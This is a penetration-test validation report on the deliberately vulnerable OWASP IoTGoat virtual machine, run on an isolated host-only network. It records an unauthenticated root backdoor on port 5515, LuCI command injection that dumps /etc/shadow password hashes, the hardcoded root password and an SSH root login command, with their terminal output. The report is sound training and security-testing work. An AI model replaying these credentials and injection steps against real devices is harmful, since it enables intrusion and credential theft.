# Task G — Live Dynamic Validation Report

**Document Reference:** Task G — Dynamic Validation  
**Test Environment:** VMware Workstation Pro (Official OWASP IoTGoat Virtual Machine)  
**Active Target Virtual Machine IP:** `192.168.116.129`  
**Final Status:** **Definitive Confirmation and Successful Live Non-Destructive Replication**

---

## 1. Executive Summary

Dynamic security validation was conducted on the running OWASP IoTGoat virtual machine hosted in VMware Workstation. Using strictly non-destructive techniques within an isolated environment, this phase verified key static and reverse engineering findings on the live target.

All operations were executed directly against the active target VM (`192.168.116.129`) using read-only execution primitives.

### 1.1 Test Environment Isolation Verification

Dynamic testing was restricted strictly to an isolated environment. To substantiate this, the live target interface was correlated against the hypervisor adapter configuration:

- Guest interface `br-lan` (bridging `eth0`) holds `192.168.116.129/24` with hardware address `00:0c:29:dd:24:94` (`ip addr` on the target).
- In `Sources/IoTGoat-x86.vmx`, `ethernet1.generatedAddress = 00:0c:29:dd:24:94` with `ethernet1.connectionType = "hostonly"`. The NAT adapter (`ethernet0`, `00:0c:29:dd:24:8a`, `pciSlotNumber = "-1"`) was not active in the guest.

MAC correlation therefore confirms the target was reachable **exclusively over the VMware host-only segment** (`192.168.116.0/24`), with no NAT or bridged path to the physical network or the internet — satisfying strict lab isolation requirements. Evidence: `logs/network_isolation_mac_correlation.log`.

---

## 2. Dynamic Validation Scenarios & Technical Evidence

### Test Scenario 1: Live Verification of Covert TCP Root Backdoor on Port 5515 (`shellback`)
* **Vulnerability Reference:** Task D & Task F Hypothesis 01
* **Target Endpoint:** Network port `192.168.116.129:5515` (TCP)
* **Custom Test Script:** `Task-G_Dynamic-Validation/scripts/test_live_backdoor.py`
* **Terminal Execution Log:**
```text
[*] Connecting to 192.168.116.129:5515 ...
[+] Banner received:
[***]Successfully Connected to IoTGoat's Backdoor[***]

[*] Sending command: id; uname -a; cat /etc/openwrt_release
[+] Command output:
uid=0(root) gid=0(root)
Linux IoTGoat 4.14.95 #0 SMP Wed Jan 30 12:21:02 2019 i686 GNU/Linux
DISTRIB_ID='OpenWrt'
DISTRIB_RELEASE='18.06.2'
DISTRIB_REVISION='r7676-cddd7b4c77'
DISTRIB_TARGET='x86/generic'
DISTRIB_ARCH='i386_pentium4'
DISTRIB_DESCRIPTION='OpenWrt 18.06.2 r7676-cddd7b4c77'
DISTRIB_TAINTS='no-all busybox'

[+] Test completed successfully!
```
* **Live Test Result:** **Confirmed (Immediate unauthenticated remote root shell access)**
* **Associated Log:** `logs/live_backdoor_test.log`

#### Photographic Evidence: Live Interaction with Port 5515 Root Shell
![Live Backdoor Interaction Evidence](../evidence/01(backdoor_live_shell).png)

---

### Test Scenario 2: Live Verification of LuCI Web Command Injection (`webcmd`)
* **Vulnerability Reference:** Task C & Task F Hypothesis 02
* **Target Endpoint:** `https://192.168.116.129/cgi-bin/luci/admin/iotgoat/webcmd`
* **Custom Test Script:** `Task-G_Dynamic-Validation/scripts/test_live_webcmd.py`
* **Terminal Execution Log:**
```text
[*] Logging into LuCI on 192.168.116.129 with root:iotgoathardcodedpassword ...
[+] Login response URL: https://192.168.116.129/cgi-bin/luci/
[+] Session Cookies: ['sysauth=941ceecc0a05d9cd48bad3b3f5888427']
[*] Posting command to https://192.168.116.129/cgi-bin/luci/admin/iotgoat/webcmd ...
[+] LIVE RCE COMMAND INJECTION OUTPUT:
==================================================
uid=0(root) gid=0(root)
Linux IoTGoat 4.14.95 #0 SMP Wed Jan 30 12:21:02 2019 i686 GNU/Linux
root:$1$Jl7H1VOG$Wgw2F/C.nLNTC.4pwDa4H1:18145:0:99999:7:::
iotgoatuser:$1$79bz0K8z$Ii6Q/if83F1QodGmkb4Ah.:18145:0:99999:7:::
==================================================
```
* **Live Test Result:** **Confirmed (Remote code execution exfiltrating `/etc/shadow` as root)**
* **Associated Log:** `logs/live_webcmd_test.log`

#### Photographic Evidence: Command Injection Exploitation
![Web Command Injection Dynamic Exploit Evidence](../evidence/01(web_command_injection).png)

---

### Test Scenario 3: Live Web Administration Authentication via Hardcoded Credentials
* **Vulnerability Reference:** Task C & Task F Hypothesis 03
* **Target Endpoint:** Web portal `https://192.168.116.129/`
* **Live Test Result:**
  * Successfully established administrative session using `root` and `iotgoathardcodedpassword`.
  * Authentication cookie `sysauth` was generated and full dashboard control obtained.

#### Photographic Evidence: LuCI Login Portal & Overview Dashboard
![LuCI Web Login Portal](../evidence/01(load-URL).png)

![Authenticated LuCI Overview Dashboard](../evidence/02(luci_dashboard).png)

---

### Test Scenario 4: Live Service Port Audit & Probe

* Verified listening daemon sockets across the target IP `192.168.116.129`: SSH (22), DNS (53), Web (80/443), and Shellback Backdoor (5515).
* **Associated Log:** `logs/live_ssh_port_scan.log`
* **Network Ping Log:** `logs/vm_network_ping.log`

---

### Test Scenario 5: Live Interactive SSH Root Login Authentication
* **Vulnerability Reference:** Task C dropbear configuration review (FIND-04); related to credential hypothesis H-03
* **Target Endpoint:** `192.168.116.129:22` (Dropbear SSH 2017.75)
* **Command Executed:** `ssh -oHostKeyAlgorithms=+ssh-rsa root@192.168.116.129`
* **Authentication Method:** Password (`iotgoathardcodedpassword`)
* **Live Test Result:** **Confirmed (Interactive root shell access obtained)**
* **Technical Note:** Modern OpenSSH clients disable `ssh-rsa` by default; explicitly enabling legacy RSA host key negotiation via `-oHostKeyAlgorithms=+ssh-rsa` was mandatory to authenticate against the embedded Dropbear 2017.75 daemon.
* **Associated Log:** `logs/live_ssh_root_login.log`

#### Photographic Evidence: Interactive SSH Root Login
![Live SSH Root Login](../evidence/03(live_ssh_root_login).png)

---

## 3. Dynamic Validation Deliverables & Findings Matrix

| Test ID | Evaluated Finding | Port & Protocol | Associated Log | Validation Status | Observed Technical Impact |
|:--- |:--- |:--- |:--- |:--- |:--- |
| **DYN-01** | TCP Root Backdoor `shellback` | TCP 5515 | `logs/live_backdoor_test.log` | **Confirmed** | Unauthenticated remote root shell access |
| **DYN-02** | OS Command Injection in LuCI | TCP 443 / 80 | `logs/live_webcmd_test.log` | **Confirmed** | Remote code execution exfiltrating `/etc/shadow` |
| **DYN-03** | Default Hardcoded Root Passwords | TCP 443 / LuCI | `logs/live_webcmd_test.log` | **Confirmed** | Full administrative web session takeover (`sysauth`) |
| **DYN-04** | Active Service Port Exposure | TCP 22, 53, 80, 443, 5515 | `logs/live_ssh_port_scan.log` | **Confirmed** | 5 active listening network services |
| **DYN-05** | Target Network Reachability | ICMP (192.168.116.129) | `logs/vm_network_ping.log` | **Confirmed** | Live, stable, zero-loss network reachability |
| **DYN-06** | Test Environment Isolation (MAC Correlation) | Host-only VMnet | `logs/network_isolation_mac_correlation.log` | **Confirmed** | Target reachable only via host-only adapter; no external egress |
| **DYN-07** | Password-Based Root Authentication over SSH | TCP 22 / SSH | `logs/live_ssh_root_login.log` | **Confirmed** | Interactive root shell access authenticated with hardcoded password |
